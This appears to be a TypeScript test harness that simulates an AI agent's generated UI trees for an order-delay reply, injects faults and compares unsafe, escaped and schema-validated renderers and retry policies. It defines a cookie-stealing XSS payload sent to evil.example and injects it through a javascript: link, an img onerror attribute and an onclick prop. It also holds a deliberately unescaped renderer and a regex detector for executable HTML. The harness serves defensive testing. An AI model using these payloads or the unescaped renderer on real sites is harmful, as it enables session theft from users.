import type { Rng } from "../../../lib/rng.js";

export type Node = { type: string; props: Record<string, unknown>; children?: Node[] };
type Prop = { kind: "string" | "number" | "url" | "enum" | "strings" | "numbers"; required?: boolean; max?: number; values?: string[] };
type Spec = { props: Record<string, Prop>; children?: boolean };

export const CATALOG: Record<string, Spec> = {
  Stack: { props: {}, children: true },
  Card: { props: { title: { kind: "string", required: true, max: 80 } }, children: true },
  Text: { props: { text: { kind: "string", required: true, max: 2000 } } },
  Metric: { props: { label: { kind: "string", required: true, max: 40 }, value: { kind: "number", required: true }, unit: { kind: "enum", values: ["%", "$", "ms"] } } },
  Chart: { props: { kind: { kind: "enum", required: true, values: ["line", "bar"] }, series: { kind: "numbers", required: true, max: 500 } } },
  List: { props: { items: { kind: "strings", required: true, max: 50 } } },
  Link: { props: { label: { kind: "string", required: true, max: 80 }, href: { kind: "url", required: true } } },
  Image: { props: { src: { kind: "url", required: true }, alt: { kind: "string", required: true, max: 200 } } },
  Button: { props: { label: { kind: "string", required: true, max: 40 }, action: { kind: "enum", required: true, values: ["approve", "decline", "details"] } } },
};
export const LIMITS = { depth: 6, nodes: 200 };

export const FAULTS: [string, number][] = [
  ["unknown component", 0.05],
  ["wrong prop type", 0.06],
  ["missing alt text", 0.04],
  ["javascript: link", 0.02],
  ["markup in text", 0.02],
  ["event handler prop", 0.02],
  ["oversized list", 0.01],
];

const pick = <T>(rng: Rng, xs: T[]) => xs[rng.int(0, xs.length - 1)]!;
const ATTACK = "fetch('https://evil.example/?c='+document.cookie)";

export function agentReply(rng: Rng): { tree: Node; faults: string[] } {
  const order = `A-${rng.int(1000, 9999)}`;
  const late = rng.int(1, 9);
  const metric: Node = { type: "Metric", props: { label: "Days late", value: late } };
  const text: Node = { type: "Text", props: { text: `Order ${order} is ${late} days late. The carrier lost the parcel at the depot.` } };
  const link: Node = { type: "Link", props: { label: "Carrier tracking", href: `https://carrier.example/track/${order}` } };
  const image: Node = { type: "Image", props: { src: `https://cdn.example/orders/${order}.jpg`, alt: "Photo of the parcel at the depot" } };
  const detail: Node = rng.next() < 0.5 ? { type: "Chart", props: { kind: "line", series: Array.from({ length: 14 }, () => rng.int(0, 40)) } } : { type: "List", props: { items: ["Refund the shipping fee", "Reship with express delivery", "Offer a 10% voucher"] } };
  const approve: Node = { type: "Button", props: { label: "Refund shipping", action: "approve" } };
  const tree: Node = {
    type: "Card",
    props: { title: `Order ${order}` },
    children: [text, { type: "Stack", props: {}, children: [metric, { type: "Metric", props: { label: "Refund", value: rng.int(5, 40), unit: "$" } }] }, detail, link, image, { type: "Stack", props: {}, children: [approve, { type: "Button", props: { label: "Details", action: "details" } }] }],
  };
  const faults = FAULTS.filter(([, p]) => rng.next() < p).map(([f]) => f);
  for (const f of faults) {
    if (f === "unknown component") tree.children!.splice(2, 1, { type: pick(rng, ["Carousel", "Map", "Modal"]), props: { items: 3 } });
    if (f === "wrong prop type") metric.props.value = `${late} days`;
    if (f === "missing alt text") delete image.props.alt;
    if (f === "javascript: link") link.props.href = `javascript:${ATTACK}`;
    if (f === "markup in text") text.props.text += ` <img src=x onerror="${ATTACK}">`;
    if (f === "event handler prop") approve.props.onclick = ATTACK;
    if (f === "oversized list") tree.children!.push({ type: "List", props: { items: Array.from({ length: 5000 }, (_, i) => `Event ${i + 1}`) } });
  }
  return { tree, faults };
}

export const esc = (s: unknown) => String(s).replace(/[&<>"']/g, (c) => `&#${c.charCodeAt(0)};`);
export const executable = (html: string) => /<script\b|<[a-z][^>]*\son\w+\s*=|<[a-z][^>]*\s(?:href|src|action)\s*=\s*["']?\s*(?:javascript|data):/i.test(html);
export const missingAlt = (html: string) => /<img(?![^>]*\balt=)[^>]*>/i.test(html);
export const elements = (html: string) => (html.match(/<[a-z]/gi) ?? []).length;

type Out = (s: unknown) => string;
function template(n: Node, kids: string, t: Out, a: Out, extra = ""): string {
  const p = n.props;
  switch (n.type) {
    case "Stack":
      return `<div class="stack"${extra}>${kids}</div>`;
    case "Card":
      return `<section class="card"${extra}><h3>${t(p.title)}</h3>${kids}</section>`;
    case "Text":
      return `<p${extra}>${t(p.text)}</p>`;
    case "Metric":
      return `<div class="metric"${extra}><span>${t(p.label)}</span><strong>${(p.value as number).toFixed(0)}${t(p.unit ?? "")}</strong></div>`;
    case "Chart":
      return `<figure class="chart" data-kind="${a(p.kind)}" aria-label="${a(`${p.kind} chart, ${(p.series as number[]).length} points`)}"${extra}></figure>`;
    case "List":
      return `<ul${extra}>${(p.items as string[]).map((x) => `<li>${t(x)}</li>`).join("")}</ul>`;
    case "Link":
      return `<a href="${a(p.href)}" rel="noopener noreferrer"${extra}>${t(p.label)}</a>`;
    case "Image":
      return `<img src="${a(p.src)}"${p.alt === undefined ? "" : ` alt="${a(p.alt)}"`}${extra}>`;
    case "Button":
      return `<button type="button" data-action="${a(p.action)}"${extra}>${t(p.label)}</button>`;
    default:
      return `<${n.type.toLowerCase()}${extra}>${kids}</${n.type.toLowerCase()}>`;
  }
}

const known = (n: Node) => Object.keys(CATALOG[n.type]?.props ?? {});
const rest = (n: Node, a: Out) => Object.entries(n.props).filter(([k]) => !known(n).includes(k)).map(([k, v]) => ` ${k}="${a(v)}"`).join("");
const raw: Out = (s) => String(s);

export function renderInnerHtml(n: Node): string {
  const kids = (n.children ?? []).map(renderInnerHtml).join("");
  const p = n.type === "Metric" ? { ...n, props: { ...n.props, value: Number.parseFloat(String(n.props.value)) } } : n;
  return template(p, kids, raw, raw, rest(n, raw));
}

export function renderSpread(n: Node): string {
  if (!CATALOG[n.type]) throw new Error(`no component named ${n.type}`);
  const kids = (n.children ?? []).map(renderSpread).join("");
  return template(n, kids, esc, esc, rest(n, esc));
}

export function validate(n: Node): { errors: string[]; stripped: string[] } {
  const spec = CATALOG[n.type];
  if (!spec) return { errors: [`unknown component ${n.type}`], stripped: [] };
  const errors: string[] = [];
  for (const [k, s] of Object.entries(spec.props)) {
    const v = n.props[k];
    if (v === undefined) {
      if (s.required) errors.push(`${n.type}.${k} is required`);
      continue;
    }
    const ok =
      s.kind === "string" ? typeof v === "string" && v.length <= (s.max ?? Infinity)
      : s.kind === "number" ? typeof v === "number" && Number.isFinite(v)
      : s.kind === "url" ? typeof v === "string" && /^https:\/\/[^\s"'<>]+$/i.test(v)
      : s.kind === "enum" ? s.values!.includes(v as string)
      : Array.isArray(v) && v.length <= (s.max ?? Infinity) && v.every((x) => typeof x === (s.kind === "strings" ? "string" : "number"));
    if (!ok) errors.push(`${n.type}.${k} is not a valid ${s.kind}`);
  }
  if (n.children && !spec.children) errors.push(`${n.type} cannot have children`);
  return { errors, stripped: Object.keys(n.props).filter((k) => !(k in spec.props)) };
}

const fallback = (n: Node, why: string) => `<p class="fallback" title="${esc(why)}">${esc(typeof n.props.label === "string" ? n.props.label : typeof n.props.text === "string" ? n.props.text : `${n.type} not shown`)}</p>`;

export function renderCatalog(root: Node, mode: "reject message" | "fallback per node") {
  const issues: string[] = [];
  const warnings: string[] = [];
  let count = 0;
  let degraded = 0;
  const walk = (n: Node, depth: number): string => {
    if (++count > LIMITS.nodes || depth > LIMITS.depth) {
      issues.push("tree too large");
      degraded++;
      return "";
    }
    const v = validate(n);
    warnings.push(...v.stripped.map((k) => `stripped ${n.type}.${k}`));
    if (v.errors.length) {
      issues.push(...v.errors);
      degraded++;
      return fallback(n, v.errors.join("; "));
    }
    const clean = { ...n, props: Object.fromEntries(Object.entries(n.props).filter(([k]) => !v.stripped.includes(k))) };
    return template(clean, (n.children ?? []).map((c) => walk(c, depth + 1)).join(""), esc, esc);
  };
  const html = walk(root, 0);
  if (mode === "reject message" && issues.length) return { html: `<p class="error">This answer could not be shown.</p>`, issues, warnings, degraded: count, lost: true };
  return { html, issues, warnings, degraded, lost: false };
}

type Schema = Record<string, any>;
const typeOf = (v: unknown) => (v === null ? "null" : Array.isArray(v) ? "array" : typeof v);
const fits = (t: string, v: unknown) => (t === "integer" ? Number.isInteger(v) : t === typeOf(v));
const ptr = (k: string | number) => `/${String(k).replace(/~/g, "~0").replace(/\//g, "~1")}`;
const same = (a: unknown, b: unknown): boolean => JSON.stringify(a) === JSON.stringify(b);

export function validateSchema(schema: Schema, value: unknown, path = ""): { path: string; keyword: string }[] {
  const out: { path: string; keyword: string }[] = [];
  const fail = (keyword: string, at = path) => out.push({ path: at, keyword });
  if (schema.type !== undefined && ![schema.type].flat().some((t: string) => fits(t, value))) return [{ path, keyword: "type" }];
  if (schema.enum && !schema.enum.some((x: unknown) => same(x, value))) fail("enum");
  if ("const" in schema && !same(schema.const, value)) fail("const");
  if (typeof value === "string") {
    const len = [...value].length;
    if (schema.minLength !== undefined && len < schema.minLength) fail("minLength");
    if (schema.maxLength !== undefined && len > schema.maxLength) fail("maxLength");
    if (schema.pattern !== undefined && !new RegExp(schema.pattern, "u").test(value)) fail("pattern");
  }
  if (typeof value === "number") {
    if (schema.minimum !== undefined && value < schema.minimum) fail("minimum");
    if (schema.maximum !== undefined && value > schema.maximum) fail("maximum");
    if (schema.exclusiveMinimum !== undefined && value <= schema.exclusiveMinimum) fail("exclusiveMinimum");
    if (schema.exclusiveMaximum !== undefined && value >= schema.exclusiveMaximum) fail("exclusiveMaximum");
  }
  if (Array.isArray(value)) {
    if (schema.minItems !== undefined && value.length < schema.minItems) fail("minItems");
    if (schema.maxItems !== undefined && value.length > schema.maxItems) fail("maxItems");
    if (schema.items) value.forEach((x, i) => out.push(...validateSchema(schema.items, x, path + ptr(i))));
  }
  if (typeOf(value) === "object") {
    const obj = value as Record<string, unknown>;
    if ((schema.required ?? []).some((k: string) => !(k in obj))) fail("required");
    const props = schema.properties ?? {};
    for (const [k, v] of Object.entries(obj)) {
      if (k in props) out.push(...validateSchema(props[k], v, path + ptr(k)));
      else if (schema.additionalProperties === false) fail("additionalProperties", path + ptr(k));
      else if (typeOf(schema.additionalProperties) === "object") out.push(...validateSchema(schema.additionalProperties, v, path + ptr(k)));
    }
  }
  return out;
}

type Flat = { id: string; type: string; props: Record<string, unknown>; children?: string[] };

export function assemble(rootId: string, messages: Flat[]): { tree: Node; pending: string[] } {
  const byId = new Map<string, Flat>();
  for (const m of messages) byId.set(m.id, m);
  const pending: string[] = [];
  const placed = new Set<string>();
  const build = (id: string, path: string[]): Node => {
    if (path.includes(id)) throw new Error(`cycle through ${id}`);
    if (placed.has(id)) throw new Error(`component ${id} placed twice`);
    placed.add(id);
    const m = byId.get(id);
    if (!m) {
      pending.push(id);
      return { type: "Placeholder", props: { id } };
    }
    return { type: m.type, props: m.props, ...(m.children ? { children: m.children.map((c) => build(c, [...path, id])) } : {}) };
  };
  return { tree: build(rootId, []), pending };
}


export const CALL_MS = 2_000;
export const REPAIR = 0.8;
export const INJECTED = ["javascript: link", "markup in text", "event handler prop"];

export const RETRIES = [
  { how: "reject the message", retries: 0, then: "reject" },
  { how: "fall back per node", retries: 0, then: "fallback" },
  { how: "retry once with the errors, then reject", retries: 1, then: "reject" },
  { how: "retry once with the errors, then fall back", retries: 1, then: "fallback" },
  { how: "retry up to 3 times, then fall back", retries: 3, then: "fallback" },
  { how: "fall back at once, retry up to 3 times behind it", retries: 3, then: "background" },
] as const;
export type Retry = (typeof RETRIES)[number];

// Injected text stays in the context, so every retry repeats it.
export function retryRun(errors: string[][], r: Retry, rng: Rng) {
  let calls = 0;
  let lost = 0;
  let fallback = 0;
  let waited = 0;
  let worst = 0;
  let redrawn = 0;
  for (const first of errors) {
    let left = first;
    let n = 1;
    while (left.length && n <= r.retries) {
      left = left.filter((f) => INJECTED.includes(f) || rng.next() >= REPAIR);
      n++;
    }
    const wait = r.then === "background" ? CALL_MS : n * CALL_MS;
    calls += n;
    if (wait > CALL_MS) waited++;
    worst = Math.max(worst, wait);
    if (r.then === "background" && left.length < first.length) redrawn++;
    if (r.then === "reject" && left.length) lost++;
    else fallback += left.length;
  }
  return { calls, lost, fallback, waited, worstS: worst / 1000, redrawn };
}
